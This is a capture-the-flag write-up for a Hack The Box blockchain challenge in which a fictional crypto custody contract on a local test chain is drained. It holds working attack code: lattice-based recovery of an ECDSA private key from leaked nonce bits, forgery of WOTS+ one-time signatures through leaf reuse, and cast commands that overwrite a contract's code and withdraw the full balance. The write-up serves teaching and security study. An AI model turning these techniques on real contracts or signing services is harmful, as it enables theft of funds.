---
type: challenge
platform: Hack The Box
category: "blockchain"
difficulty: "hard"
status: Documents
date_started: 2026-08-11
date_completed: 2026-08-11
tags:
  - htb
  - challenge
---

# Lazarus - Rewind 1

## Overview

**Category:** blockchain
**Difficulty:** hard
**Platform:** Hack The Box
**Date:** 2026-08-11

> [!note] Challenge Scenario
>
> > "Vantage" is a fictional crypto bank holding 1.5 billion dollars, claiming a
> > "quantum proof" vault. Every payout from the custody Diamond contract requires
> > BOTH a post-quantum XMSS/WOTS+ one-time signature from a cold signer AND an
> > ECDSA co-signature from a guardian anti-fraud bot, over the same EIP-712
> > withdrawal digest. Empty the vault; `GET /flag` returns the flag once the vault
> > balance is 0.
>
> English summary: A Diamond (EIP-2535) custody contract holds 100 ETH. Withdrawals
> require a WOTS+/XMSS one-time signature (cold signer) and a guardian ECDSA
> co-signature over the same EIP-712 `Withdrawal` digest. Two HTTP endpoints are
> given: a Flask oracle (guardian cosign, cold signer, and a `/reorg` "sequencer
> backup/restore" path) and a JSON-RPC (`anvil` v1.7.1, chainId 31337). Goal: drain
> the vault to 0 and read the flag.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

The custody flow is `WithdrawFacet.withdraw(intent, xmssSig[67], authPath[], guardianSig)`:

- `digest` = EIP-712 `Withdrawal(address to,uint256 amount,uint256 leafIndex,bytes32 salt)`,
  domain `VantageRollup` v`1`, `chainId=31337`, `verifyingContract=diamond`.
- Checks in order: `!usedLeaf[leafIndex]`; `_recover(digest, guardianSig) == guardian`
  (raw `ecrecover`, `v<27` fixup, **no low-s, no domain binding**);
  `IAntiFraud(antiFraud).assertOk(intent, dailyLimit)`; then
  `WotsVerifier.verify(sig, digest, pubSeed, leafIndex, authPath, xmssRoot)`.
- On success: marks `usedLeaf`, sends `amount` via `.call`, emits `Withdrawn`/`Drained`.

Three independent weaknesses stack up:

1. **Guardian ECDSA nonce is biased** and `/reorg` leaks the top 128 bits of every
   issued nonce (`high_parts[i]`, `low_bits=128`). This is a textbook Hidden Number
   Problem — the guardian private key is recoverable by lattice reduction.
2. **WOTS+ is a one-time signature**, but `/reorg` rewinds `signer_counter` back to
   3 and resets `usedLeaf`, so the cold signer can be made to re-sign many distinct
   messages at the **same leaf 3**. WOTS+ chains walk forward, so re-signing exposes
   ever-lower chain values until the entire secret-key layer for leaf 3 is revealed,
   allowing forgery of an arbitrary digest at that leaf.
3. **`_recover` uses raw `ecrecover` with no domain binding**, so once the guardian
   key is known, any 32-byte withdrawal digest can be co-signed. The anti-fraud gate
   is a **metamorphic contract at a fixed create2 address** whose code `/reorg`
   clears, and the RPC exposes **anvil admin methods**, so the 1-ETH daily limit can
   be removed and the vault drained in a single call.

Key values / IoCs:

- guardian addr: `0xe564ecf22e84adaed242f204f92d515c8ccb03c2`
- diamond/target: `0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512`
- metamorphic anti-fraud: `0x18ad336e0fafcec3de44ec210c805d7cd510d763`
- MetamorphicFactory: `0xdc64a140aa3e981100a9beca4e685f962f0cf6c9`
- xmssRoot: `0x1616c81f78acc4b5b57e3ed33bea3836803c7287fdcf780cd92944af93075442`
- pubSeed: `0x414e4b51f7ba5c0fe741a92569a6587e9819ad0b2f9b94fc0d5e44ddfdda4e0a`
- dailyLimit: 1 ETH; vault: 100 ETH; tree depth 10 (1024 leaves)
- Merkle node prefix: `0x026e6f6465`; WOTS W=16, LEN=67 (64 message nibbles + 3 checksum)
- metamorphic init code: `hex"5f5f5f5f335afa3d5f5f3e3d5ff3"`

## Exploitation

### Stage 1 — Guardian private key via biased-nonce HNP (secp256k1)

Collect attestations, then leak the high nonce bits via `/reorg`:

- POST `/guardian/cosign` 62 times, then `GET /guardian/issued` → `{h, r, s}` where
  `h` is the actually-signed domain-separated hash.
- POST `/reorg` leaks `high_parts[i]` and `low_bits=128`, aligned 1:1 with the 62
  attestations.
- Nonce model: `k_i = high_parts[i]*2^128 + e_i` with `0 <= e_i < 2^128`.
- From `s_i*k_i = h_i + r_i*d (mod n)`: `k_i = A_i*d + B_i (mod n)` with
  `A_i = s_i^{-1} r_i`, `B_i = s_i^{-1} h_i`; so `e_i = A_i*d + C_i (mod n)` with
  `C_i = (B_i - high_i*2^128) mod n` and `e_i` small.

Build the HNP lattice and read out `d`:

```python
#!/usr/bin/env python3
# Stage 1: recover guardian private key from biased ECDSA nonces (HNP + LLL).
from fpylll import IntegerMatrix, LLL
from Crypto.Hash import keccak

n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141  # secp256k1 order
B = 1 << 128            # nonce low-part bound (top 128 bits known)
K = n // B              # residual weight so K*e ~ n

# hs, rs, ss, highs come from /guardian/issued + /reorg (aligned 1:1)
def recover_d(hs, rs, ss, highs):
    m = len(hs)
    A, C = [], []
    for h, r, s, hi in zip(hs, rs, ss, highs):
        si = pow(s, -1, n)
        A.append((si * r) % n)
        C.append((si * h - hi * B) % n)     # e_i = A_i*d + C_i (mod n), e_i small


    # rows: m*(residual) + d-generator + embedding
    dim = m + 2
    M = IntegerMatrix(dim, dim)
    for i in range(m):
        M[i, i] = n * K                      # n * K on the diagonal (modular reduction)
        M[m, i] = A[i] * K                   # d generator column
        M[m + 1, i] = C[i] * K               # embedding of the constant term
    M[m, m] = 1                              # weight-1 recovers d in this column
    M[m + 1, m + 1] = n                      # embedding weight n


    L = LLL.reduction(M)
    for row in range(dim):
        emb = L[row, m + 1]
        if abs(emb) == n:                    # embedding column == +/- n -> real short vector
            sign = 1 if emb == n else -1
            d = (sign * L[row, m]) % n
            if valid(d):
                return d
    raise RuntimeError("d not found; collect more attestations")

def eth_addr_from_priv(d):
    # derive uncompressed pubkey, keccak256, take last 20 bytes (pycryptodome/ecdsa)
    ...

def valid(d):
    return eth_addr_from_priv(d).lower() == "0xe564ecf22e84adaed242f204f92d515c8ccb03c2"
```

Result: `guardian priv = 0x75dd8076634c20b13f97237c01a6cd288833452c864dd7cfa498318f1bbd4aad`,
verified by deriving `0xe564ecf22e84adaed242f204f92d515c8ccb03c2`. Because `_recover`
uses raw `ecrecover` with no domain separation and no low-s check, this key forges a
guardian co-signature over **any** 32-byte withdrawal digest.

### Stage 2 — WOTS+ one-time-signature reuse ("Rewind") → universal forgery at leaf 3

WOTS+ chains walk **forward**: `sig[i]` is the chain value at height `d[i]`
(the i-th nibble). From a chain value at height `t` you can derive any height `>= t`
by hashing forward. So knowing the value at the **lowest** height (ideally 0, the
WOTS secret) for each of the 67 positions lets you sign an **arbitrary** digest at
that leaf.

- `/reorg` rewinds `signer_counter` to 3 and resets `usedLeaf`, so calling `/reorg`
  before each `POST /signer/sign` lands every signature on leaf 3 over a different
  deterministic domain-separated digest.
- Collect 340 genuine leaf-3 signatures over distinct messages. Across all of them
  the minimum revealed chain height reaches 0 for all 64 message-nibble positions
  (0/1 for the 3 checksum positions), effectively revealing the whole leaf-3 secret
  layer.

Build a chain-value oracle and forge:

```python
#!/usr/bin/env python3
# Stage 2: WOTS+ chain-value oracle + universal forge at leaf 3.
from Crypto.Hash import keccak

W, LEN1, LEN2, LEN = 16, 64, 3, 67
PUB_SEED = bytes.fromhex("414e4b51f7ba5c0fe741a92569a6587e9819ad0b2f9b94fc0d5e44ddfdda4e0a")

def k256(*parts):
    h = keccak.new(digest_bits=256)
    for p in parts: h.update(p)
    return h.digest()

def digits(digest32: bytes):
    ds = []
    for b in digest32:
        ds.append(b >> 4); ds.append(b & 0xF)        # 64 message nibbles
    csum = sum((W - 1 - d) for d in ds)              # checksum over message nibbles
    ds += [(csum >> 8) & 0xF, (csum >> 4) & 0xF, csum & 0xF]  # 3 checksum nibbles
    return ds                                        # 67 digits total


def chain(out: bytes, chain_idx: int, start: int, steps: int):
    # exact on-chain _chain packing: keccak(pubSeed(32) || chainIdx(u16) || t(u16) || out(32))
    for t in range(start, start + steps):
        out = k256(PUB_SEED, chain_idx.to_bytes(2, "big"), t.to_bytes(2, "big"), out)
    return out

# oracle[i] = (lowest_known_height, value_at_that_height) built from 340 leaf-3 sigs
def build_oracle(observed):        # observed: list of (digest32, sig[67])
    oracle = [(W, None)] * LEN
    for digest32, sig in observed:
        for i, d in enumerate(digits(digest32)):
            if d < oracle[i][0]:
                oracle[i] = (d, sig[i])              # sig[i] is chain value at height d
    return oracle


def forge(target_digest32, oracle):
    out = []
    for i, dt in enumerate(digits(target_digest32)):
        h0, v = oracle[i]
        assert h0 <= dt, f"pos {i}: need height {dt} but only have {h0}"
        out.append(chain(v, i, h0, dt - h0))         # hash forward from h0 to dt
    return out                                       # forged sig[67]
```

The Python reimplementations of `digits()`, `_chain`, `_leafFromSig`, and the Merkle
step (node prefix `0x026e6f6465`) reproduce the on-chain committed root
`0x1616c81f...` exactly for a genuine signature, confirming byte-accurate packing.
The leaf-3 auth path is taken from any genuine leaf-3 signature.

### Stage 2b — EIP-712 digest reconstruction (matches `withdrawalDigest()`)

```python
#!/usr/bin/env python3
# Off-chain EIP-712 Withdrawal digest, verified equal to the contract view via `cast call`.
from Crypto.Hash import keccak
def k256(b):
    h = keccak.new(digest_bits=256); h.update(b); return h.digest()

DIAMOND = bytes.fromhex("e7f1725E7734CE288F8367e1Bb143E90bb3F0512")
CHAIN_ID = 31337

TYPEHASH = k256(b"Withdrawal(address to,uint256 amount,uint256 leafIndex,bytes32 salt)")
DOMAIN_TH = k256(b"EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)")
domain_sep = k256(
    DOMAIN_TH + k256(b"VantageRollup") + k256(b"1")
    + CHAIN_ID.to_bytes(32, "big") + b"\x00"*12 + DIAMOND
)


def withdrawal_digest(to: bytes, amount: int, leaf_index: int, salt: bytes) -> bytes:
    struct_hash = k256(
        TYPEHASH + b"\x00"*12 + to
        + amount.to_bytes(32, "big") + leaf_index.to_bytes(32, "big") + salt
    )
    return k256(b"\x19\x01" + domain_sep + struct_hash)
```

Choosing `salt = 0` yields a digest that already satisfies all forgery constraints
(all target digits reachable from the leaf-3 oracle).

### Stage 3 — Metamorphic anti-fraud restore (unblock + remove limit)

After `/reorg`, `withdraw` reverted with empty (`0x`) data. `debug_traceCall` showed
`ecrecover(0x01)` returned the guardian address (guardian sig OK), but the STATICCALL
to the anti-fraud address `0x18ad336e...` returned empty because `/reorg` had
**cleared its code**; solc's high-level bool-returning call reverts when
`extcodesize == 0`.

- **Intended path:** the metamorphic anti-fraud lives at a fixed create2 address
  whose code can be swapped. `MetamorphicFactory.deploy(salt, runtime)` uses fixed
  transient init code `hex"5f5f5f5f335afa3d5f5f3e3d5ff3"` (staticcalls
  `caller()`=factory fallback returning `stagedRuntime`, then returns it), so the
  create2 address depends **only** on `salt + initHash`, not the runtime. Redeploy
  with the permissive `AntiFraudV1` (always-true) runtime to restore the call and
  bypass the daily limit. (The exact setup create2 salt for `0x18ad336e...` was not
  recoverable in time.)
- **Actual unblock used:** the RPC exposes anvil admin methods, so `anvil_setCode`
  placed the `AntiFraudV1` (always-true) runtime at `0x18ad336e...`. This both
  restored the anti-fraud call and removed the 1-ETH `dailyLimit` gate
  (`assertOk` now returns true for any amount), enabling a single full-balance drain.

```bash
# Restore permissive anti-fraud runtime at the fixed metamorphic address.
cast rpc anvil_setCode 0x18ad336e0fafcec3de44ec210c805d7cd510d763 "$V1_RUNTIME" \
  --rpc-url "$RPC"
```

### Stage 4 — Drain

Assemble the final `withdraw` call: intent `(to=player, amount=100 ETH, leafIndex=3, salt=0)`,
forged WOTS `sig[67]`, leaf-3 auth path, and the forged guardian `(r,s,v)`. Dry-run
with `cast call`, then send:

```bash
cast send 0xe7f1725E7734CE288F8367e1Bb143E90bb3F0512 \
  "withdraw((address,uint256,uint256,bytes32),bytes32[67],bytes32[],bytes)" \
  "($PLAYER,100000000000000000000,3,0x00..00)" \
  "[$WOTS_SIG_67]" "[$AUTH_PATH]" "$GUARDIAN_SIG" \
  --private-key "$PLAYER_KEY" --rpc-url "$RPC"
```

The transaction succeeded (status 1), emitting `Withdrawn` + `Drained` for 100 ETH;
the vault balance dropped to 0. `GET /flag` then returned `{"solved": true, ...}`.

Root-cause lessons:

1. A biased nonce leaking MSBs is fatal to ECDSA — it collapses to the Hidden Number
   Problem and yields the private key via lattice reduction.
2. WOTS/XMSS are strictly one-time; any state rewind (`/reorg`) that permits
   re-signing at the same leaf collapses to full secret-key exposure and universal
   forgery at that leaf.
3. Raw `ecrecover` without domain binding, plus a metamorphic (code-swappable) trust
   anchor, plus exposed anvil admin methods, compound the break into a single drain.

> [!info] Tools Used
>
> - `python3`
> - `pycryptodome`
> - `fpylll`
> - `foundry_cast`
> - `debug_traceCall`
> - `anvil_setCode`

## Flag

`HTB{...}`
